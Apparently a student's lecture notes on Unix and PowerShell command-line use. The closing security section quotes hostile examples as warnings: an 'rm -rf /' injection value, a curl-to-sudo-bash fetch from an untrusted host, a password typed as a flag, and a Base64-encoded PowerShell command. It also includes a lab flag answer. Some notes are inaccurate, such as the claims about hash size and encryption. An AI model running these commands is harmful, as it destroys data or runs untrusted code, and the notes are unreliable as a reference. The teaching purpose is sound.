# CLI

## History
History
* **1950s – batch**: cards in, printed output hours later. Nothing to type at.
* **1960s–80s** – terminal: time-sharing; Unix (1969) added the shell and pipe.
* **1980s–90s** – GUI: the WIMP / desktop metaphor - windows, icons, menus, pointer - then Windows 95 hid the prompt.
* **2000s–now** – the CLI returns: the Internet runs on headless servers. Headless Servers (image from Wikimedia/V.Grigas) The GUI won the desktop. Servers rarely have a GUI.

**Notes**:
* Logging in remotely on things like servers, you don't have access to a mouse and keyboard directly connected, so the most efficient way to work on them is to use the command line

## Why Use the Command Line?
* **It composes**. Small tools joined by pipes do work no single program was written for.
* **It is complete.** A GUI shows the options in its menus; the CLI shows all of them, scripting ones included.
* **It is repeatable.** A script runs the same way twice; clicks have to be remembered.
* **It is where the work is.** Servers are headless, reached over SSH, and all that is left when a GUI will not start.

_It is also stable: the same commands on Linux, macOS and WSL,_
_little changed since the 1970s._

**Notes**:
* Commands are repeatable, you can paste a command from your machine into another and it works.
* * Repeating clicks is much harder than copy+pasting text
* Servers we use nowadays is logging in remotely and using a terminal which runs there, so no keyboard + mouse
* Nothing major has changed since the 1970s

## Different Shells (CLIs)
* **The Unix family:** one shell language, several shells
* * **Bash**: POSIX sh plus extras (arrays, [[ ]]); the default on most Linux
* * **Zsh**: the same language with more to configure; the default on macOS
* **The Windows family**: same idea, different pipe
* * **PowerShell**: the administration shell; its pipe carries .NET objects, not text
* * **CMD**: legacy and unmaintained, not deprecated
* * **WSL**: Bash / Zsh run in a Linux system inside Windows

* **Not shells**: cloud CLIs (aws, az) and language REPLs (python, node)

**Notes**:
* CMD hasn't received much love, the most recent update was auto-complete, lol.
* There are other command lines that are not shells, like cloud services: Azure, AWS etc, they all have a command line for different configurations
* * point being: there are different types of command lines
* * for example, python you can interact with it in a command line
* * but they are not running on a shell, like zsh and Bash

## Useful commands
## Navigation & File Manipulation
<img width="541" height="371" alt="image" src="https://github.com/user-attachments/assets/fc7560f2-d200-4245-883e-477115aa92ff" />

**Notes**:
* Why would we want to use some of these commands?
* * It is faster: auto-complete is king
* * Interface can be sluggish
* * Needed for scripts for automation
* Many commands have different flags
* * -a : give all hidden files
* * -r : recursively
* * -f : force, like force delete, but it does not override rw permissions
* Very important: **man** page!
* * explains what the commands do
* * More powerful than google, **because** not all systems are the same and commands may differ
* * man pages always show commands for _your system_!

## Navigation & File Manipulation
<img width="541" height="371" alt="image" src="https://github.com/user-attachments/assets/5ba5af7c-9086-4d6c-8941-13497934faa7" />

**Notes**:
* Reading files can easily be done on the terminal
* pager : shows less, previously was called more, but someone made a better version and called it less
* first few lines: use head
* last few lines: use tail 
* tail -f : f flag is follow, allows you to watch entries as they are being entered.
* grep -R : looks recursively in more than one file to find the pattern
* find : . -name "X" -> means find a file with name "X" 
* * you can ask for like: give me all the files that have been modified in the last few minutes

## find: Walking the Tree
<img width="537" height="370" alt="image" src="https://github.com/user-attachments/assets/2aa4561d-85ee-4670-8ea1-a141cb52b4be" />

**Notes**:
* the star symbol "*" is a wildcard, and doing "*.tmp" with find, you find all files ending with tmp.
* -type f : can filter by file types, like f for file
* -type d : give me directories not files
* "find ." : the '.' (dot) tells the command what level to start finding, dot means we start at the current directory.
* Why does '*.log' in quotes matter?
* * The shell itself before running the command actually replaces the files in the search essentially, you will end up finding fewer files than you would hope, so you might not even be aware that you are getting the incorrect results 
* ls -l : gives the long list, not just the names
* Find allows you to act on results, not just get a list
* * e.g. -exec rm {} \; -> Removes the files found by find, always try without exec first to see what you are actually executing on.

## Pipes - The Glue of the Command Line
<img width="533" height="353" alt="image" src="https://github.com/user-attachments/assets/156a926e-e83e-4951-b7b2-aee470fd40ad" />

**Notes**:
* Pipes are done with '|'
* **Advantage**: Both commands run at the same time
* * Both command1 and command2 run in parallel

## Redicrection: <, >, >>, 2>, tee
<img width="530" height="366" alt="image" src="https://github.com/user-attachments/assets/aa62774f-8988-4b58-95e5-51bfcdf3bedd" />

**Notes**:
* Redirection '>'
* * cmd > out.txt : means redirect the output of cmd to out.txt
* * cmd < out.txt > out.txt, this always reads an empty file, because of the order of operations, you can't read and write to a file with the same command
* Double redirections '>>':
* * appends to files instead of overwriting it
* 2> :
* * redirects the standard error stream
* /dev/null is like a blackhole in Unix, special file that isn't stored anywhere, the kernel reads it and throws it away
* * not an actual file on the harddrive, but it's not actually there
* * writing to this makes things vanish

## A pipeline Example
<img width="536" height="368" alt="image" src="https://github.com/user-attachments/assets/a4d3d906-62e7-4deb-a28a-9ec58e211c9b" />

**Notes**:
* cmd | tee log.txt : takes input from previous command and produces the same thing for standard out, expands it further and also writes it to a file
* Although pipes run synchronously, with tail this isn't true, because it needs to have a result to take last 3

## Text Process: tr and sed
<img width="539" height="365" alt="image" src="https://github.com/user-attachments/assets/a6c36292-f806-4888-80c6-44f9dcd1e5cd" />

**Notes**:
* tr 'a-z' 'A-Z' allows us to replace lowercase chars with uppercase
* sed 's/find/replace/g' : is a search and replace
* * operates on all lines in the input
* * comes with its own programming language, long man page
* * can use regex here

## Text processing: cut and awk
<img width="525" height="362" alt="image" src="https://github.com/user-attachments/assets/978daadb-d09f-4960-bcb7-eebf7e6f0872" />

**Notes**:
* awk: comes with it's own programming language
* * awk '{print $2}' prints column 2
* * awk '{print $N}' prints the nth column

## Text processing: sort, uniq, comm
<img width="533" height="365" alt="image" src="https://github.com/user-attachments/assets/eb22bb2c-e478-434c-980e-affe47e92675" />

**Notes**:
* uniq : good for filtering output to only uniques (drops duplicates)
* * only looks at adjacent duplicates (so next to each other) if they are not they won't be filtered out
* * that's why it's most of the time paired with sort
* * comm: finds the different between two sorted files

## Globs vs. Regex
<img width="542" height="370" alt="image" src="https://github.com/user-attachments/assets/641c23b2-61af-42da-9275-edb5cd18a091" />

**Notes**
* Globs: star patterns, like *.jpg (file glob pattern)
* * command glob '?' : matches

## Quoting: What the Shell Does First
<img width="533" height="365" alt="image" src="https://github.com/user-attachments/assets/09e78d25-9199-42a0-8223-7f57f8a415bc" />

**Notes**:
* Be careful with spaces!
* * f="my file"; rm $f : makes it so we delete both my AND file!
* to give output to a construct, like look for certain files THEN delete, we can use the $(..): rm $(ls *.tmp) : list files ending in .tmp and then remove them.

## Regular Expression (RE) Syntax
<img width="540" height="367" alt="image" src="https://github.com/user-attachments/assets/e5dfa312-c4fc-46e7-b3e9-f7825c8b8848" />

**Notes**:
* (x | y) is not a pipe in regex, but it's an OR operand
* \ is a match symbol, called quote, for example:
* * x\+ we are quoting + and doing one or more
* * x+ we are literally doing x+ (plus)
* there are "old" and "new" or "basic" and "extended" regex
* from one or more x and down.. these are not in the "basci" regex, but in the extended
* to use extended regular expressions use the -E flag

## Quoting: What the Shell Does first
<img width="539" height="368" alt="image" src="https://github.com/user-attachments/assets/01043fd4-073c-46a2-ad1c-3ea08483eca8" />

**Notes**:
* again, pattern here for grep **needs** to be quoted, otherwise the expression is extended first

## Regular Expression (RE) Syntax
<img width="542" height="368" alt="image" src="https://github.com/user-attachments/assets/586f6e61-0863-4f1b-9fbe-86fab0012cd1" />

#jq: Querying JSON
<img width="538" height="367" alt="image" src="https://github.com/user-attachments/assets/9eee2598-c7e6-46fc-a050-ae05c03b64dd" />

**Notes**:
* sed -E 's/([0 -9]{4}) -([0 -9]{2}) -([0 -9]{2})
* * Look for pattern with 4 digits 'dash' two digits 'dash' 2 digits
*  /\3.\2.\1/
* * Replaces the pattern by reordering the order, 3rd group goes first, 2 goes second and the 1st group goes last.

<img width="544" height="371" alt="image" src="https://github.com/user-attachments/assets/0504928e-6d2d-42b4-b069-de49e6efa445" />

**Notes**:
* JSON is very popular nowadays, why is it useful?
* * Very little syntactical overhead
* * easy to read as a human
* * easy to read in programs
* grep doesn't really work well on this, because it's hard to find patterns due to quoting
* * use a special parser instead **jq**!
* jq can be used to query JSON, like: jq '.items[] | {id, name}'
* * q -r '.items[].name'

<img width="543" height="368" alt="image" src="https://github.com/user-attachments/assets/683ec9e8-a6f1-4a69-b16a-fc8d40a6f705" />

**Notes**
* Why do we want a hash of a file?
* * So we can verify the integrity of the file, you can see if the hash works because the size of the hash should match the file for example
* echo "hello" | sha256sum
* * echo: prints whatever is afterwards
* * this doesn't directly compute the hash of "hello", but in this case it ALSO includes the linebreak because it's part of the echo command
* * echo -n "hello" | sha256sum : Here we escape the linebreak and actually get the correct hash

<img width="540" height="370" alt="image" src="https://github.com/user-attachments/assets/020beaee-3b88-44fc-b599-0b22c13128a4" />

## PowerShell
### PowerShell: The Aliases Lie
**The Trap**:
* Alises carry the Unix **names** - ls, cp, mv, rm, cat - not the **flags**.

**The real names are Verb-Noun** - Get-ChildItem;
Get-Alias ls names the cmdlet behind a nickname.

ls -la **runs and then fails**. The alias resolves and
Get-ChildItem has neither -l nor -a.

**Hidden files are -Force**: ls -Force

### Text vs. Object Streams
<img width="531" height="328" alt="image" src="https://github.com/user-attachments/assets/2143c79f-7b90-49e3-8298-3e297ceea243" />

### Tool Equivalents
<img width="517" height="226" alt="image" src="https://github.com/user-attachments/assets/5ed25b46-50ac-43ab-8a62-d03e98bb180c" />

### Where PowerShell is Not Bash
No sudo. ”Run as Administrator” opens a new
elevated session not just one command.
A script does not run by default. A .ps1 file is
blocked by the execution policy until it is changed,
and it is run by path, .\file.ps1
Function parameters are named. param($Name) in
the function, Greet -Name "John" at the call. There is
no $1.
Loops take objects, not words: ForEach-Object
receives one object at a time down the pipe.

## Editors and Script Files
### CLI Text Editors: Nano, Vim
<img width="520" height="325" alt="image" src="https://github.com/user-attachments/assets/645770a6-31c4-4201-9efc-7e026e6ca1ad" />

**Notes**:
* VIM, everyones favorite, how do you actually exit?
* * <ESC> :q! <ENTER>
* * ESC brings you into command mode
* * q is quit, ! means 'screw it' and you just quit anyways

### Script Files: Storing and Executing
<img width="515" height="319" alt="image" src="https://github.com/user-attachments/assets/51669a8f-0a89-4101-9e48-2dc6df955952" />

**Notes**
* Try to write everything in a script file instead of running commands line by line
* typically extensions are .sh (but you don't need a file extension)
* File **needs** to start with: `#!/bin/bash` (Shebang)
* * /bash/ tells us it runs as a bash, could be /python/ and so on
* to run the file you need to supply the directory './file.sh'
* Shell always looks through a list of directories in your PATH
* * this is a security feature

### Script Files: The Shebang
In Unix and Bash, the first line of a script tells the
operating system which interpreter to use:
#!/bin/bash.
Change it, e.g. to #!/usr/bin/python, and the file
behaves like a Python script.

### Scripts: Exit Status and Substitution
echo $? prints the status of the last command: 0 for
success, anything else for failure.
if grep -q pattern file; then echo "pattern found"; fi
make && ./run.sh runs the second only when the first
succeeds.
make || echo failed runs the second only when the
first fails.
now=$(date) runs the command first and substitutes
its output, so the variable holds the command
output as text.

**Notes**
* Programs have exit statuses
* * $? prints the exist status of the program
* if grep -q pattern file;
* * -q silence the output
* * prints status codes, 0 if found 1 if not found
* 0 exit code: **worked correctly** means true
* 1 exit code: **failed** means false
* so we can do if _true_ then _execute_
* logical and && runs the second only when the first first succeeds
* * reason: because first needs to be true for the second to run (both need to be true)

## Vulnerabilities in the Command Line

### Injection and Unsafe Execution
Unquoted Variable Expansion in Bash:
Unquoted expansions undergo word splitting and
pathname expansion; their contents are not
reparsed as shell syntax.
Vulnerable Code: rm $filename

**Notes**
* Watch out for unquoted variable expansions
* * What's wrong with $filename?
* * You could inject options, note the expansion

Unquoted Variable Expansion in Bash:
Unquoted expansions undergo word splitting and
pathname expansion; their contents are not
reparsed as shell syntax.
Vulnerable Code: rm $filename
Malicious Input: filename='file.txt; rm -rf /'
Result: Spaces split the expansion into multiple
arguments. rm interprets -rf as options and / as an
operand.
Fix: rm -- "$filename" - quoting keeps the value as
one argument; -- prevents a leading - from being
treated as an option.

**Notes**:
* Malicious Input: filename='file.txt; rm -rf /'
* * This basically tries to delete the whole filesystem
* * won't actually delete the whole thing due to a standard defense
* How to fix, use quotations and '--'
* * '--' : means after the dash dash come no more flags, so we stop interpreting things after dash dash have to be file names.

### Injection: The "Curl | Bash" Anti-Pattern
curl "http://untrusted.com/install.sh" | sudo bash
The Risk: You are executing code from the internet
blindly.
The Fix: Download it first, read the code, and then
(maybe) execute it.

**Notes**:
* curl "http://untrusted.com/install.sh" | sudo bash
* * Why can't we trust this?
* * We don't trust a random piece of program, so we don't want to run it as an administrator


### Operational Security: History File Leaks
History File Leaks
Shells save command history to disk (e.g.,
.bash_history).
Danger: Typing secrets in flags.
mysql -pSecret123
Result: Password is stored in plain text on the
hard drive.
Fix: Use interactive prompts or environment
variables.

**Notes**
* Your commands are stored like in "^" arrow in Unix
* but there is a problem... what about secure commands?
* What if a malicious actor or you share this on a server with improper file permissions.
* Try to never have secrets part of prompts
* instead try to have it interactive or store it where only YOU can read it


### Operational Security: Path Hijacking
Path Hijacking
The $PATH variable controls where the shell looks
for programs.
Danger: Adding . (current directory) to the start
of PATH (or in the path at all).
Scenario: Attacker puts a virus named ls in a
shared folder. You type ls, and the virus runs
instead of the real command

Rule of Thumb: Never trust input, and never trust the
current directory.

**Notes**:
* Adding "." (current dir) to safe time
* * this is bad, hackers could save a file called ls and you call ls from .
* * so we run the ls script instead of the command ls, so we are compromised

### Permission Laziness (1)
The ”chmod 777” trap
Action: Granting Read/Write/Execute
permissions to Everyone to fix a ”permission
denied” error.
Risk: Any user (or hacked web service) can
overwrite your scripts.
Scenario: Attacker modifies a startup script.
When you reboot, their malware runs with your
admin privileges.

### Permission Laziness (2)
Running as Root
Principle of Least Privilege: Always log in as a
standard user; use sudo only when necessary.
The Typo Hazard: rm -rf / home/foo/bar
(The space after the slash deletes the entire root
directory)

**Notes**
* Do not run as root or as administrator uneccesarily
* for example rm -rf / home.. with the space we try to delete the root directory
* * as a normal user, no harm done
* * as an administrator: BAD

### Tricks and Obfuscation
Unix: Wildcard Injection — Concept: Filenames can
look like flags.
1 Attacker creates a file named -rf.
2 Admin runs rm * inside that folder.
3 Shell expands * to: file1 subdir -rf.
4 Command becomes: rm file1 subdir -rf.
5 Result: rm forces a recursive delete instead of
deleting the file named ”-rf”.
PowerShell Obfuscation — Attackers hide malicious
code using Base64 to bypass text scanners.
powershell.exe -EncodedCommand ZWNobyAiaGFja2VkIg==

**Notes**
* Remember to be careful and try to use the "--" so we don't read filenames as flags
** the -EncodedCommand encrypts the commands, but virusscanners actually can't read this, so be careful

### Further Studies
How can you prevent wildcard injection attacks,
such as the one with rm * shown in the slides?
The ”Curl | Bash” Problem: Find a recent example
of a supply-chain attack where a remote script was
compromised. If you must install software this way,
what specific steps should you take to verify the
script’s integrity before running it?
Principle of Least Privilege: Why is sudo safer
than logging in as root directly? Research the
concept of the ”Audit Trail” in system logs. How
does sudo help track who did what?

### Experiments
Path Hijacking: Create a safe experiment on your
own machine (or in a VM): Create a script named ’ls’
in a local folder, modify your $PATH, and see if you
can trick your shell into running it. How do modern
OSs (Windows/Linux) try to prevent this by default?
The Un-deletable File: Create a file named ’-i’.
What happens if you try to delete it with rm -i. Why?
How do you fix it?

### Lab 3
Find your way through a randomly generated file
tree using command line tools and scripts

`cat start_here.txt`
Welcome. This forest hides 15 flags along THREE separate trails (5 flags each), and each trail is a DIFFERENT kind of challenge:
  Trail 1 - text & file manipulation
  Trail 2 - JSON / jq
  Trail 3 - log analysis

Each trail begins in one of these files (locate each with  find . -name <name> ):
  Trail 1: trail1_b1d8fc867d.txt
  Trail 2: trail2_e18e5eaac3.txt
  Trail 3: trail3_5e23c4639f.txt

In EVERY file along a trail:
  1. The file is full of decoy flags. The real flag only falls out when you wrangle the data the way the file's HINT describes - usually by CHAINING several tools together. The steps get harder as you go.
  2. To find the NEXT file in that trail, hash the flag you just found:
        printf '%s' '<the flag>' | sha256sum | cut -c1-16
     Append .txt; that is the next file's name. Find it with:
        find . -name <result>.txt
  If you extract a wrong (decoy) flag, the hash points nowhere - so get each flag right.

  SAVE YOUR FLAGS as you go so you do not lose them, e.g.:
        echo <flag> >> ~/flags.txt

Submit the 5 flags of each trail, in order, in that trail's box.

## Challenge 1:
find . -name "trail1_*"
* Gives the "trail" as an ouput

grep '^TARGET: ' ./exilaywv/vttiibbf/ihfmeojv/btckyxyh/wiydcddk/xyyllrvd/xwxgwnfo/xzhrpciy/ftcrkfji/trail1_b1d8fc867d.txt | cut -d' ' -f2
FLAG_0_ucgjgksqruiogpaa

* '^TARGET: ' : Regular expression